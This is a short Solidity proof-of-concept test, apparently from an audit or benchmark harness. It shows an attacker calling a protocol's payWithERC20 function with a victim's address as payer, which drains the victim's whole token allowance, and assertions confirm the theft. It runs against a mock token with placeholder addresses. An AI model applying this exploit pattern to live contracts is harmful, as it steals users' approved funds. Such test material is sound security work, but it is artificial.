// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xA77AC);

    function _setupVictimAllowance() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        _setupVictimAllowance();

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1000e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 1000e18, "attacker did not drain allowance");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim retained tokens");
    }
}
